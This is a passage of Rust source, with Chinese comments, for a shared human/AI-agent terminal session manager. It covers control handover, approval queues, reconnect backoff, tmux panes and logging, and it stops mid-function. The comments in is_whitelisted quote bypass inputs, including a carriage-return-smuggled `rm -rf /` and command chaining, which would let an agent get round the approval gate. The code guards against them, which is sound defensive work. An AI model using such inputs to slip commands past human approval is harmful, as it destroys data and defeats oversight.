//! 会话句柄：控制权状态机、exec 串行队列与执行管线、审批联动、尽力停止。
//! 作废契约（L1 §3.1 v0.5）：接管生效时，交接前未开始的全部请求作废
//! （待审批 / 已批准待执行 / 排队传输），阻塞调用返回 VoidedByHandback{brief}。

use crate::ApprovalCenter;
use session_api::transport::tokio_util_sync::CancellationToken;
use session_api::transport::{ChannelHandle, TransportSignal};
use session_api::*;
use std::collections::{HashMap, HashSet, VecDeque};
use std::io::Write as IoWrite;
use std::sync::atomic::{AtomicBool, AtomicU32, AtomicU64, AtomicUsize, Ordering};
use std::sync::{Arc, Mutex as StdMutex};
use std::time::{Duration, Instant};
use term_core::Screen;
use tokio::sync::{broadcast, oneshot, Mutex as AsyncMutex};

/// 重确认白名单（L1 §3.1：内置只读核实命令，Agent 不可自选）。
pub const RECONFIRM_WHITELIST: &[&str] = &["pwd", "printenv", "which", "ps", "systemctl status"];

/// R35 §366 并行传输上限：每会话默认 2、窗口全局 4（其余排队保持 Queued）。
pub const TRANSFER_PER_SESSION: usize = 2;
pub const TRANSFER_GLOBAL: usize = 4;

/// 内存审批表容量上限：未被人类裁决就终结的审批（超时/取消/接管）曾与已裁决
/// 条目一起永久滞留；历史真相在 vault/audit，内存只留最近窗口（超出按
/// created_at 淘汰最旧的已终态条目，Pending 永不淘汰）。
pub const APPROVAL_ITEMS_CAP: usize = 500;

/// 超限淘汰：按 created_at 摘最旧的已终态条目至容量内（Pending 保留）。
fn evict_approval_items(items: &mut HashMap<String, ApprovalItem>, cap: usize) {
    if items.len() <= cap {
        return;
    }
    let mut done: Vec<(String, chrono::DateTime<chrono::Utc>)> = items
        .iter()
        .filter(|(_, it)| it.status != ApprovalStatus::Pending)
        .map(|(id, it)| (id.clone(), it.created_at))
        .collect();
    done.sort_by_key(|(_, ts)| *ts);
    let excess = items.len() - cap;
    for (id, _) in done.into_iter().take(excess) {
        items.remove(&id);
    }
}

/// R04：断线重连调度（自动与手动两条路共用）。
///
/// 旧行为是固定 3 次、每次失败后 2s（自动）/ 1s（手动）：从断线到判死只有 ~6s，
/// 短于 sshd 重启与常见网络抖动窗口（KI-162 的现场证据），用户只能看着标签变红
/// 再手点重连。默认改为 5 次、1/2/4/8s 指数退避，首次判死窗口 ~15s；自动重连
/// 的每次等待再叠 ±20% 抖动，避免多会话在同一秒齐刷刷重连（断网风暴）。
#[derive(Clone, Debug, PartialEq)]
pub struct ReconnectPlan {
    pub max_attempts: u32,
    /// 第 i 次失败后、下一次尝试前的等待毫秒（下标越界沿用最后一档）。
    pub delays_ms: Vec<u64>,
}

impl Default for ReconnectPlan {
    fn default() -> Self {
        Self {
            max_attempts: 5,
            delays_ms: vec![1000, 2000, 4000, 8000],
        }
    }
}

impl ReconnectPlan {
    /// 第 `failed_attempt` 次（1 起）失败后的基本等待毫秒。
    pub fn delay_ms(&self, failed_attempt: u32) -> u64 {
        let idx = failed_attempt.saturating_sub(1) as usize;
        self.delays_ms
            .get(idx)
            .or_else(|| self.delays_ms.last())
            .copied()
            .unwrap_or(0)
    }
}

/// ±20% 抖动（80%..=120%）：用 UUID 首字节取随机源，core-session 不引 rand。
pub(crate) fn jitter_ms(base_ms: u64) -> u64 {
    if base_ms == 0 {
        return 0;
    }
    let r = uuid::Uuid::new_v4().as_bytes()[0] as u64; // 0..=255
    base_ms.saturating_mul(80 + r % 41) / 100
}

/// 会话日志单文件轮转阈值（超限改名 .old 重开，只留一代）。
pub const SESSION_LOG_ROTATE_BYTES: u64 = 64 * 1024 * 1024;
/// 会话日志攒批冲刷阈值（满即 flush；不满由 pump 500ms tick 兜底）。
pub const SESSION_LOG_FLUSH_BYTES: usize = 64 * 1024;

/// 会话日志句柄：BufWriter 攒批 + 字节计数（轮转判据）+ 冲刷水位。
pub struct SessionLogFile {
    pub writer: std::io::BufWriter<std::fs::File>,
    pub path: std::path::PathBuf,
    pub written: u64,
    pub flushed: u64,
    pub last_flush: Instant,
    /// 轮转阈值（new 给默认值；测试调小直测轮转语义）。
    pub rotate_at: u64,
}

impl SessionLogFile {
    pub fn new(file: std::fs::File, path: std::path::PathBuf) -> Self {
        Self {
            writer: std::io::BufWriter::new(file),
            path,
            written: 0,
            flushed: 0,
            last_flush: Instant::now(),
            rotate_at: SESSION_LOG_ROTATE_BYTES,
        }
    }

    /// 追加一段：单文件超限先轮转（改名 .old 覆盖上一代，只留一代），满
    /// 64KB 或距上次冲刷 ≥500ms 才 flush（其余由 pump 静默 tick 兜底）。
    pub fn append(&mut self, data: &str) -> std::io::Result<()> {
        if self.rotate_at > 0 && self.written >= self.rotate_at {
            let _ = std::fs::rename(&self.path, self.path.with_extension("old.log"));
            let file = std::fs::OpenOptions::new()
                .create(true)
                .append(true)
                .open(&self.path)?;
            *self = SessionLogFile::new(file, self.path.clone());
        }
        self.writer.write_all(data.as_bytes())?;
        self.written += data.len() as u64;
        if self.written - self.flushed >= SESSION_LOG_FLUSH_BYTES as u64
            || self.last_flush.elapsed() >= Duration::from_millis(500)
        {
            self.writer.flush()?;
            self.flushed = self.written;
            self.last_flush = Instant::now();
        }
        Ok(())
    }
}

/// 重确认退出条件：人类执行任意成功命令即证明现场活着（`ls`/`cd` 等普通操作
/// 不应让标签永远停在「待核实」）；Agent 仍只认只读白名单，避免借重确认窗口
/// 执行副作用命令。
pub(crate) fn reconfirm_done(actor: &Actor, cmd: &str) -> bool {
    actor.is_human() || is_whitelisted(cmd)
}

pub fn is_whitelisted(cmd: &str) -> bool {
    let t = cmd.trim();
    // 仅限单条简单命令：复合（; && || | &）、替换（$(` )、重定向（><）、换行
    // 一律退出白名单——防 `pwd && <任意命令>` 借前缀绕过审批与重确认门槛。
    // \r 同样是命令分隔（PTY 行规程把每个 CR 当 Enter；`pwd\rrm -rf /` 会拆成
    // 两条先后执行、第二条完全不经审批——审计 S2/R3）；\0 顺手封死。
    const UNSAFE_CHARS: &[char] = &[';', '&', '|', '`', '\n', '\r', '\0', '>', '<'];
    // 控制字符（DEL/BS/ESC 等）能让终端行编辑把「白名单前缀」改写成任意命令：
    // `pwd\x7f\x7f\x7fRemove-Item ...` 在 PTY/PSReadLine 里最终不是 pwd。
    if t.is_empty()
        || t.chars().any(char::is_control)
        || t.contains(UNSAFE_CHARS)
        || t.contains("$(")
    {
        return false;
    }
    RECONFIRM_WHITELIST
        .iter()
        .any(|w| t == *w || t.starts_with(&format!("{w} ")))
}

/// UTF-8 安全截断（审计 R2）：cap 落在多字节字符中间时回退到字符边界——
/// 直接 `text[..cap]` 切中多字节即 panic（中文产品 + GBK 主机输出几乎必含多字节）。
/// 返回 (截断文本, 是否发生了截断)。
pub fn truncate_utf8(text: &str, cap: usize) -> (String, bool) {
    if text.len() <= cap {
        return (text.to_string(), false);
    }
    let mut end = cap;
    while end > 0 && !text.is_char_boundary(end) {
        end -= 1;
    }
    (text[..end].to_string(), true)
}

/// POSIX 单引号包裹（tmux 联动二）：tmux new-window 的命令串要穿过远端登录
/// shell 与 tmux 自己的 `/bin/sh -c` 两层解析——单引号内仅 `'` 需要处理
///（`'\''` 三段式），`$`/反引号/双引号/换行全部原样保真。
pub(crate) fn sh_single_quote(s: &str) -> String {
    format!("'{}'", s.replace('\'', "'\\''"))
}

/// tmux 专窗执行的分隔协议（收割文本 → (stdout, exit_code)）：
/// `RC=<i32>\nOUT\n` 之后是原样输出。`split_once` 取首个分隔——rc 行只能是
/// 数字，首个 `\nOUT\n` 必定是协议头，输出内容里再出现同串也不会误切。
pub(crate) fn split_tmux_exec_out(text: &str) -> Option<(String, i32)> {
    let rest = text.strip_prefix("RC=")?;
    let (rc_line, out) = rest.split_once("\nOUT\n")?;
    let rc = rc_line.trim().parse::<i32>().ok()?;
    Some((out.to_string(), rc))
}

/// 组装 tmux 专窗执行命令（tmux 联动二核心一行）：
/// `{ <cmd> 2>&1; echo "$?" > <rc>.tmp; } | tee <out>; mv <rc>.tmp <rc>`。
/// 语义三件事：①`2>&1` 合流（窗口里用户看到全量输出）；②`tee` 落盘副本供
/// 收割、窗格实时可见（旁观价值所在）；③rc 经 `.tmp` 写入、`mv` 在 tee 退出
/// **之后**发生——`mv` 的原子出现即「输出已完整」的完成信号，无竞态窗口。
pub(crate) fn tmux_window_shell(cmd: &str, out: &str, rc: &str) -> String {
    format!("{{ {cmd} 2>&1; echo \"$?\" > {rc}.tmp; }} | tee {out}; mv {rc}.tmp {rc}")
}

/// 决策消息（Decision 之外还有作废路径）。
pub enum DecisionMsg {
    Decide(Decision),
    Voided,
}

#[derive(Debug, Clone)]
pub struct RunningExec {
    pub mode: ExecMode,
    pub cancel: CancellationToken,
    pub started: Instant,
}

// ---- tmux 面板（一标签多 tmux 会话）：同连接附加交互 PTY 通道 ----

/// 面板输出积压上限：订阅（FE 格子 xterm 挂上来）前的解码后字节暂存；
/// 超限丢最旧——积压只覆盖「开格 → 订阅」的毫秒级窗口与短暂后台期。
pub const PANE_MUX_BACKLOG_CAP: usize = 256 * 1024;

/// 每会话面板格数上限（主视图 + 5 格 = 3×2 网格；再多每格字符数不够用）。
pub const PANE_MAX: usize = 5;

/// 重建退避：第 n 次重试睡 BACKOFF × 2^(n-1)（5s/10s/20s/40s——睡在取串行锁
/// 之前，一个名字反复失败不堵其余名字、也不挡下一次重连触发）；预算内未成等
/// 下一次触发源（重连尾/单格掉线）。
pub const PANE_REBUILD_BACKOFF: std::time::Duration = std::time::Duration::from_secs(5);
/// 退避重试预算（首触发 + 4 次重试：5s/10s/20s/40s）。
pub const PANE_REBUILD_RETRIES: u32 = 4;

/// 开格失败分类（重建据此决定条目去留）：Transient=瞬时（掉线途中/通道失败，
/// 保留待下次触发）；Gone=远端会话确认不存在（摘除）；Fatal=请求本身不成立
/// （非法名/撞主视图/超上限/重复，摘除或直接报给用户）。
pub enum PaneOpenError {
    Transient(Error),
    Gone(Error),
    Fatal(Error),
}

impl PaneOpenError {
    pub fn into_error(self) -> Error {
        match self {
            PaneOpenError::Transient(e) | PaneOpenError::Gone(e) | PaneOpenError::Fatal(e) => e,
        }
    }
}

/// 面板通道分发器：**单订阅者**模型。订阅前字节积压；首个订阅者（FE 格子）
/// 订阅时接走全部积压转直播；订阅者消失（格子换装/关闭）回落积压。
#[derive(Default)]
pub struct PaneMux {
    pub backlog: VecDeque<Vec<u8>>,
    pub backlog_bytes: usize,
    pub sub: Option<tokio::sync::mpsc::UnboundedSender<Vec<u8>>>,
}

/// 一条面板通道（core 侧）：transport 交互通道 + 解码后输出分发。
/// 无屏幕/无重放环/无检查点——面板是纯流视图，历史深度靠格子 xterm 自身
/// scrollback；检查点与透视镜立案未做（面板定位是「瞄一眼」的用法）。
pub struct TmuxPane {
    pub id: u32,
    /// 面板按 id 认会话、按名显示：tmux 侧改名（C-b $ 等）后由此锁保护的名字
    /// 随探针刷新（tmux_reconcile_names），通道是 attach 在同一会话上的 client，
    /// 改名后照常工作。
    pub tmux_session: StdMutex<String>,
    /// 不可变 tmux 会话标识（`#{session_id}`，`$N`）：改名不换号——对账、重建、
    /// 去重全按它认。极老 tmux 拿不到时为空串（退化按名认）。
    pub tmux_sid: String,
    /// 落账 tmux_sid 时 tmux 服务器的 pid（0=拿不到）：id 只在服务器一生内唯一，
    /// 服务器重启后从 $0 重排——按 id 解析/对账前先比 pid，跨纪元回落按名。
    pub born_server_pid: u32,
    pub ch: Box<dyn session_api::transport::InteractiveChannel>,
    pub mux: StdMutex<PaneMux>,
    /// 掉线死亡（非用户结束）：条目保留在表里，快照报 alive=false——前端格子
    /// 保留旧画面加遮罩，重建成功后以新 pane_id 原位换装（布局不塌缩）。
    pub dead: AtomicBool,
    /// 最近一次 PTY 尺寸（重建沿用，免得新 client 先按默认尺寸画一帧）。
    pub size: StdMutex<(u16, u16)>,
    /// 开格时刻（结束审计记存活时长：秒级即结束多半是 attach 本身失败）。
    pub born: std::time::Instant,
}

impl TmuxPane {
    /// 当前显示名（tmux 侧改名后随探针刷新，故走锁）。
    pub fn name(&self) -> String {
        self.tmux_session.lock().unwrap().clone()
    }
    pub fn is_named(&self, name: &str) -> bool {
        *self.tmux_session.lock().unwrap() == name
    }
    pub fn set_name(&self, name: String) {
        *self.tmux_session.lock().unwrap() = name;
    }

    /// 该格子接着的会话（id 与来源纪元一并带上：同会话判定按 id 优先，见
    /// `TmuxBinding::is_same`）。
    pub fn binding(&self) -> crate::tmux_view::TmuxBinding {
        crate::tmux_view::TmuxBinding {
            name: self.name(),
            id: self.tmux_sid.clone(),
            server_pid: self.born_server_pid,
        }
    }

    /// 解码后输出推送（面板泵唯一写入口）：直播优先；订阅者消失回落积压；
    /// 积压超限淘汰最旧。
    pub fn push_decoded(&self, data: &[u8]) {
        let mut mux = self.mux.lock().unwrap();
        if let Some(tx) = &mux.sub {
            if tx.send(data.to_vec()).is_ok() {
                return;
            }
            mux.sub = None; // 订阅者已消失 → 回落积压
        }
        mux.backlog.push_back(data.to_vec());
        mux.backlog_bytes += data.len();
        while mux.backlog_bytes > PANE_MUX_BACKLOG_CAP {
            match mux.backlog.pop_front() {
                Some(front) => mux.backlog_bytes = mux.backlog_bytes.saturating_sub(front.len()),
                None => break,
            }
        }
    }
}

pub struct SessionHandle {
    pub id: SessionId,
    pub host: Host,
    pub kind: String, // "local" | "ssh"
    /// R41（§6.6/S09）会话**真实创建时刻**（构造期一次写入，之后不变）。
    /// 此前 `list_sessions` 填的是查询时刻（每次轮询都变）——详情里的「创建时间」
    /// 因此是假值；R41 改为构造期快照。
    pub created_at: chrono::DateTime<chrono::Utc>,
    /// KI-103：用户给标签起的自定名（前端 tabNames 经 set_tab_name 同步而来）。
    /// 本是前端纯内存态、按 sid 键控，恢复重建新 sid 后丢失；落到句柄后随退出快照
    /// （RestoreEntry.tab_name）带走，恢复回填。None=未改名（展示退回 host_name）。
    pub tab_name: StdMutex<Option<String>>,
    /// 本地终端建会话时选的 shell 可执行路径（仅 local 会话；None=默认解析）。
    /// 写入 `SessionInfo.local_shell` 与退出快照：工作空间存档据此记住每个本机标签
    /// 用的 shell，恢复时原样新开（本地终端一等公民轮）。
    pub local_shell: StdMutex<Option<String>>,
    /// 视图身份（设计文档 §5.3）：前端给这个面板的主视图生成的稳定 id，经
    /// set_view_id 同步。前端存档按它认得「这条快照属于哪个面板」——同主机分屏的
    /// 两半结构签名可能全等（都是未改名的纯 shell），签名认不出谁是谁。随退出快照
    /// （RestoreEntry.view_id）带走、恢复后重新附着。None=旧前端/未下发。
    pub view_id: StdMutex<Option<String>>,
    pub channel: Arc<dyn ChannelHandle>,
    pub screen: AsyncMutex<Screen>,
    pub output_tx: broadcast::Sender<OutputEvent>,

    // 控制权（短临界区）
    pub owner: AsyncMutex<ControlOwner>,
    pub state: AsyncMutex<SessionState>,
    pub generation: AtomicU64,
    pub transitions: AsyncMutex<Vec<(chrono::DateTime<chrono::Utc>, String)>>,
    pub last_human_input: AsyncMutex<Option<Instant>>,
    pub verification_hits: AtomicU64,

    // C3（R24）：shell 集成态（Disabled/Pending/Ready/Unavailable；SessionInfo 派生源）
    pub integration: StdMutex<session_api::IntegrationState>,
    /// R26（§6.4）：自动重连停止旗标——stop_auto_reconnect 置位后重试循环在
    /// 下一检查点（≤250ms）落 Disconnected；新断线周期/手动重连入口复位。
    pub retry_stop: AtomicBool,
    /// R04：重连调度（次数与退避阶梯）。每次断线周期入口读取一份快照——重连
    /// 中途改配置不影响在飞周期，语义简单可测。
    pub reconnect_plan: StdMutex<ReconnectPlan>,
    /// 泵代际：spawn_pump 每次先递增并持有自己的号。on_transport_reconnect 置
    /// Disconnected 与泵自检之间有 await 空窗，手动重连可在此间隙拉起新泵——
    /// 旧泵若按旧状态判定继续跑，就是双泵双写屏；其迟到的一次 is_alive=false
    /// 又会把健康会话打进重连（假断线）。代际不符 = 你已被替换，立即退出。
    pub pump_gen: AtomicU64,
    /// 找茬轮 F1：探针检出非 POSIX 远端（Windows OpenSSH 的 cmd/PowerShell 登录
    /// shell，没有 printf）——run_shell 快速拒绝旗标（否则该会话每次 exec 白等
    /// 10s 才报不可用）；reinject 重探时复位。
    pub remote_shell_blocked: AtomicBool,
    /// 找茬轮 F2：在飞探针任务句柄。reinject 前 abort 旧任务——broadcast 跨
    /// 重连存活，旧任务同样收得到新连接的探针输出，不中止则 fish 补写可能双写。
    pub probe_task: StdMutex<Option<tokio::task::JoinHandle<()>>>,
    /// tmux 联动：最近一次探测的远端 tmux 状态（list_sessions 下发源）。
    /// 探测失败/超时**保留上次结果**——断线后 exec_fresh 必失败，而断线横幅
    /// 要展示的恰是断线前仍在运行的会话清单。
    pub tmux: StdMutex<session_api::TmuxStatus>,
    /// tmux 视图（主视图与 tmux 的关系，按事实管理；模型与三条不变量见
    /// `tmux_view.rs`）：客户端身份（主 PTY 的 tty）、此刻接着的会话、在途预占、
    /// 本视图的绑定。一个临界区读整份事实——此前五个字段各带一把锁，锁序靠纪律。
    pub tmux_view: StdMutex<crate::tmux_view::TmuxView>,
    /// 本视图 tmux 接入/分离流程的串行锁（流程含核验轮询，跨 await）：同视图两次
    /// 接入并发时，后一次等前一次落定后按**事实**决策（已在目标=无事可做），不会
    /// 对着刚接上的 tmux 再注入一行明文。
    pub tmux_flow: AsyncMutex<()>,
    // ---- tmux 面板（一标签多 tmux 会话）：同连接附加交互 PTY 通道 ----
    /// 面板通道表（pane_id → 通道）。掉线死亡的条目保留（dead=true）直至重建
    /// 换装；用户结束（远端 exit）与显式关闭才移除。
    pub panes: StdMutex<HashMap<u32, Arc<TmuxPane>>>,
    /// 面板愿望清单（tmux 会话名，顺序=前端格子顺序）：开格增、关格/用户结束
    /// 删、重连重建的唯一事实源；远端会话**确认**消失时由重建摘除。
    pub pane_wishlist: StdMutex<Vec<String>>,
    /// pane_id 发号器（会话内单调递增，重建不回绕——前端以 sid:pane_id 寻址，
    /// id 变化即「旧格已死、新格重建」的对账信号）。
    pub pane_seq: AtomicU32,
    /// 重建串行锁：掉线时 N 个面板泵 + 重注入会并发触发重建，串行化后每轮在锁内
    /// 重读「哪些名字缺活通道」——同名不会被两个重建任务各开一条。
    pub pane_rebuild_lock: AsyncMutex<()>,
    // ---- 十八轮：会话日志（tap 在 pump；句柄由 set_session_logging 装卸）----
    pub log_file: StdMutex<Option<SessionLogFile>>,
    pub log_path: StdMutex<Option<std::path::PathBuf>>,
    // exec 串行队列
    pub exec_slot: AsyncMutex<()>,
    pub queue_waiters: AtomicUsize,
    /// 排队（未开始）exec —— 接管时全部作废并列出。
    pub pending: StdMutex<Vec<ExecId>>,

    /// 每个未完成 exec 的取消令牌。
    pub live_execs: StdMutex<HashMap<ExecId, CancellationToken>>,
    /// 运行中（已开始执行）——尽力停止的对象。
    pub running: StdMutex<HashMap<ExecId, RunningExec>>,
    /// 排队传输。
    pub transfers: StdMutex<HashMap<TransferId, CancellationToken>>,
    /// R35 §366 每会话并行传输闸（默认 2；排队者保持 Queued，先于同目标锁获取）。
    pub xfer_gate_session: Arc<tokio::sync::Semaphore>,
    /// send_keys 会话级授权（接管即失效）。
    pub send_keys_auth: StdMutex<HashSet<String>>,

    /// 任务目标/交接留言（R9：人类写给 Agent；随会话存亡，经 SessionBrief.goal 暴露）。
    pub goal: StdMutex<Option<String>>,

    /// R42（§6.7）：该会话是否曾被 Agent 持有控制权。构造期按 owner 定初值，
    /// `handback` 置真。UI 据此把「首次委托」与「曾被接管后交还」的入口措辞分开。
    pub ever_agent_owned: AtomicBool,

    // ---- C10 输出订阅（R11）----
    /// 字节事件序号（每 session 单调递增；仅在 pump 持 screen 锁的临界区内推进，
    /// 与屏幕状态线性化一致）。
    pub output_seq: AtomicU64,
    /// 最近一次检查点捕获时的 seq（resync「检查点更近」判定用）。
    pub last_ckpt_seq: AtomicU64,
    /// 原始字节重放环（(seq, bytes)，淘汰制；resync 无损重放窗口）。
    pub replay: StdMutex<ReplayRing>,
    /// 活跃订阅身份 → 取消信号（subscribe 注册 / unsubscribe 移除并触发桥 task 退出）。
    pub subs: StdMutex<HashMap<String, tokio::sync::watch::Sender<bool>>>,
    /// 最近一次输出的时刻（进程单调时钟，毫秒；KI-148 活跃度快照用）。初值 = 建连——
    /// 「建连算一次活动」，首屏输出还没到不该先算闲置。与 output_seq 同在 feed_output_fn
    /// 的线性化点内更新：每产生一个 Raw 帧记一次。输出帧只广播给订阅者，而订阅在
    /// 点开标签时才建，没点开过的会话前端一帧都收不到，「有没有在输出」只有核心知道。
    /// 只读不锁。
    pub last_output_ms: AtomicU64,

    pub center: Arc<ApprovalCenter>,
}

/// 进程单调时钟（毫秒，自进程内第一次调用起算）。只用来算「距上次输出多久」的差值——
/// 取墙钟会被校时拨动，系统休眠不计入对活跃度无所谓（唤醒后连接多半要重连、输出自会刷新）。
fn mono_ms() -> u64 {
    static T0: std::sync::OnceLock<Instant> = std::sync::OnceLock::new();
    T0.get_or_init(Instant::now).elapsed().as_millis() as u64
}

/// 重放环容量：8 MiB 或 8192 帧，先到先淘汰（前端 pending 溢出会走 resync）。
pub const REPLAY_CAP_BYTES: usize = 8 * 1024 * 1024;
pub const REPLAY_CAP_FRAMES: usize = 8192;

#[derive(Default)]
pub struct ReplayRing {
    pub q: std::collections::VecDeque<(u64, Vec<u8>)>,
    pub bytes: usize,
}

impl ReplayRing {
    pub fn push(&mut self, seq: u64, data: Vec<u8>) {
        self.bytes += data.len();
        self.q.push_back((seq, data));
        while self.bytes > REPLAY_CAP_BYTES || self.q.len() > REPLAY_CAP_FRAMES {
            match self.q.pop_front() {
                Some((_, d)) => self.bytes -= d.len(),
                None => break,
            }
        }
    }

    /// (from, ∞) 区间内连续重放的起点是否仍被覆盖（首帧 seq <= from+1）。
    pub fn covers_from(&self, from: u64) -> bool {
        match self.q.front() {
            Some(&(s, _)) => s <= from + 1,
            None => false,
        }
    }
}

impl SessionHandle {
    pub fn new(
        id: SessionId,
        host: Host,
        kind: String,
        channel: Arc<dyn ChannelHandle>,
        screen: Screen,
        center: Arc<ApprovalCenter>,
        owner: ControlOwner,
    ) -> Arc<Self> {
        let (output_tx, _) = broadcast::channel(4096);
        // 转发状态事件桥（T44 真机冒烟补口）：transport 写口回调 → Changed 广播。
        // UI 事件驱动刷新转发面板；盲轮询兜底保留（timer 节流场景见 ForwardEvent 注释）
        {
            let tx = center.forwards_tx.clone();
            let sid = id.clone();
            channel.set_forward_event_cb(Arc::new(move |_fid| {
                let _ = tx.send(session_api::ForwardEvent::Changed {
                    session_id: sid.clone(),
                });
            }));
        }
        Arc::new(Self {
            id,
            host,
            kind,
            created_at: chrono::Utc::now(),
            tab_name: StdMutex::new(None),
            local_shell: StdMutex::new(None),
            view_id: StdMutex::new(None),
            channel,
            screen: AsyncMutex::new(screen),
            output_tx,
            // C2（B01）：构造期定 owner——无「建完再接管」窗口
            owner: AsyncMutex::new(owner),
            state: AsyncMutex::new(SessionState::Connected),
            generation: AtomicU64::new(0),
            transitions: AsyncMutex::new(Vec::new()),
            last_human_input: AsyncMutex::new(None),
            verification_hits: AtomicU64::new(0),
            exec_slot: AsyncMutex::new(()),
            queue_waiters: AtomicUsize::new(0),
            pending: StdMutex::new(Vec::new()),
            live_execs: StdMutex::new(HashMap::new()),
            running: StdMutex::new(HashMap::new()),
            transfers: StdMutex::new(HashMap::new()),
            xfer_gate_session: Arc::new(tokio::sync::Semaphore::new(TRANSFER_PER_SESSION)),
            send_keys_auth: StdMutex::new(HashSet::new()),
            goal: StdMutex::new(None),
            ever_agent_owned: AtomicBool::new(matches!(owner, ControlOwner::Agent)),
            output_seq: AtomicU64::new(0),
            last_ckpt_seq: AtomicU64::new(0),
            replay: StdMutex::new(ReplayRing::default()),
            subs: StdMutex::new(HashMap::new()),
            last_output_ms: AtomicU64::new(mono_ms()),
            integration: StdMutex::new(session_api::IntegrationState::Disabled),
            retry_stop: AtomicBool::new(false),
            reconnect_plan: StdMutex::new(ReconnectPlan::default()),
            pump_gen: AtomicU64::new(0),
            remote_shell_blocked: AtomicBool::new(false),
            probe_task: StdMutex::new(None),
            tmux: StdMutex::new(session_api::TmuxStatus {
                available: false,
                version: None,
                sessions: Vec::new(),
            }),
            tmux_view: StdMutex::new(crate::tmux_view::TmuxView::default()),
            tmux_flow: AsyncMutex::new(()),
            panes: StdMutex::new(HashMap::new()),
            pane_wishlist: StdMutex::new(Vec::new()),
            pane_seq: AtomicU32::new(0),
            pane_rebuild_lock: AsyncMutex::new(()),
            log_file: StdMutex::new(None),
            log_path: StdMutex::new(None),
            center,
        })
    }

    async fn gen_brief(&self) -> Box<SessionBrief> {
        Box::new(crate::brief::compute(self).await)
    }

    pub(crate) async fn note_transition(&self, what: &str) {
        self.transitions
            .lock()
            .await
            .push((chrono::Utc::now(), what.to_string()));
    }

    /// C10 线性化点：屏幕 feed、seq 推进、重放入环在同一临界区——
    /// 检查点/重放水位与屏幕状态一致（「不能截到已推进 seq、尚未应用到屏幕」）。
    /// pump 与测试共用，保证只有一条写入路径。
    pub async fn feed_output(&self, data: &[u8]) -> u64 {
        self.feed_output_fn(|s| {
            s.feed(data);
            data.to_vec()
        })
        .await
    }

    /// 线性化点的闭包变体：闭包在持 screen 锁时产出实际写入屏幕的字节
    /// （如 replay_fresh 的组装+应用），返回值作为该 seq 的事件入环并广播。
    /// 除测试外，一切屏幕写入都应经此或 feed_output。
    pub async fn feed_output_fn(&self, produce: impl FnOnce(&mut Screen) -> Vec<u8>) -> u64 {
        let mut s = self.screen.lock().await;
        let data = produce(&mut s);
        let seq = self
            .output_seq
            .fetch_add(1, std::sync::atomic::Ordering::AcqRel)
            + 1;
        self.replay.lock().unwrap().push(seq, data.clone());
        drop(s);
        self.last_output_ms.store(mono_ms(), Ordering::Release);
        let _ = self.output_tx.send(OutputEvent::Raw {
            sid: self.id.clone(),
            seq,
            data,
        });
        seq
    }

    /// 距最近一次输出多久（毫秒；尚无输出则距建连）。KI-148 活跃度快照用，只读原子量。
    pub fn output_idle_ms(&self) -> u64 {
        mono_ms().saturating_sub(self.last_output_ms.load(Ordering::Acquire))
    }

    /// 十八轮：pump 线性化点内的日志落盘（解码后 UTF-8 追加）。稳定轮改攒批+
    /// 轮转（SessionLogFile::append，原「随写随冲」在每 8KB 一块的高吞吐输出
    /// 下放大 IO 拖慢泵）。写失败（盘满/句柄失效）静默关日志——日志永远不能
    /// 伤到终端本身。
    pub fn log_append(&self, data: &str) {
        let mut guard = self.log_file.lock().unwrap();
        if let Some(log) = guard.as_mut() {
            if log.append(data).is_err() {
                *guard = None;
                self.log_path.lock().unwrap().take();
            }
        }
    }

    /// pump 静默 tick 兜底冲刷：500ms 内的尾巴不长期滞留 BufWriter。
    pub fn log_flush(&self) {
        let mut guard = self.log_file.lock().unwrap();
        if let Some(log) = guard.as_mut() {
            if log.flushed < log.written && log.writer.flush().is_ok() {
                log.flushed = log.written;
                log.last_flush = Instant::now();
            }
        }
    }

    /// Shell 模式执行（现场延续；边界 = OSC 133 命令块）。
    async fn run_shell(
        &self,
        actor: &Actor,
        exec_id: &ExecId,
        cmd: &str,
        opts: &ExecOpts,
        deadline: std::time::Instant,
        cancel: CancellationToken,
        trace: ApprovalTrace,
        started: Instant,
    ) -> Result<ExecResult> {
        // C3（R24）：无集成 → 副作用前拒绝 Shell 模式（禁止自动 Fresh 降级——DC3.1/契约
        // 「语义（执行前拒绝，替代静默降级）」；显式 Fresh 由调用方另行授权）。
        // DC3.3：入口重查能力，不信任缓存。
        let (integrated, prompt_ready) = {
            let s = self.screen.lock().await;
            (s.shell_integration_present(), s.prompt_ready())
        };
        if !integrated {
            // local 会话：PTY 启动时无条件注入（transport-pty 四族：bash rcfile / zsh
            // ZDOTDIR / fish -C / powershell·pwsh 脚本），集成由构造保证——此处是 shell
            // 启动竞态而非「不可用」，有界等待 OSC133（与注入后台化一致，不回退 Fresh）。
            // 超时仍无 = 环境异常，如实拒绝。
            // 但通路先验 `Some(false)`（cmd/WSL/dash 等无法注入的 shell）是**构造性**
            // 不可用：入口立即如实拒绝——此前白等 10s，还把「本地 shell 不支持」
            // 误报成 host_setting=false（「主机未启用集成」），指引面因此指向错误方向。
            // ssh 会话若主机开了集成（host_setting=true，注入已发出）：慢登录主机
            // （大 profile/慢 NFS home）首命令会跑赢 OSC133 回流，与本机同属启动竞态
            // ——同样有界等待；未开集成的 ssh 会话维持立即拒绝（本机 sshd 实测首命令
            // 快于 Git-bash profile 时必现）。
            if self.kind == "local" && self.channel.shell_integration_hint() == Some(false) {
                return Err(Error::ShellIntegrationUnavailable {
                    available: session_api::ShellCapability {
                        integration_present: false,
                        prompt_ready,
                        host_setting: false,
                    },
                });
            }
            if self.kind != "local" && self.host.shell_integration != Some(true) {
                return Err(Error::ShellIntegrationUnavailable {
                    available: session_api::ShellCapability {
                        integration_present: false,
                        prompt_ready,
                        host_setting: false,
                    },
                });
            }
            if self.kind != "local" && self.remote_shell_blocked.load(Ordering::Relaxed) {
                // 找茬轮 F1：探针判定非 POSIX 远端（cmd/PowerShell 登录 shell）。
                // 立即拒绝，不进 10s 等待（该会话每次 exec 白等 10s 是找茬轮
                // 实锤的存量痛）。
                return Err(Error::ShellIntegrationUnavailable {
                    available: session_api::ShellCapability {
                        integration_present: false,
                        prompt_ready,
                        host_setting: true,
                    },
                });
            }
            let wait_deadline = Instant::now() + Duration::from_secs(10);
            loop {
                {
                    let s = self.screen.lock().await;
                    // 集成标记 + prompt_ready（B 晚于注入片段清屏）双条件：只等 saw_133
                    // 会在片段多行回显仍在流中时放行，首命令捕获窗吃进注入回显
                    // （本机 Git-bash 逐行回显慢于容器时必现；与重连注入同一纪律）。
                    if s.shell_integration_present() && s.prompt_ready() {
                        break;
                    }
                }
                if Instant::now() >= wait_deadline {
                    return Err(Error::ShellIntegrationUnavailable {
                        available: session_api::ShellCapability {
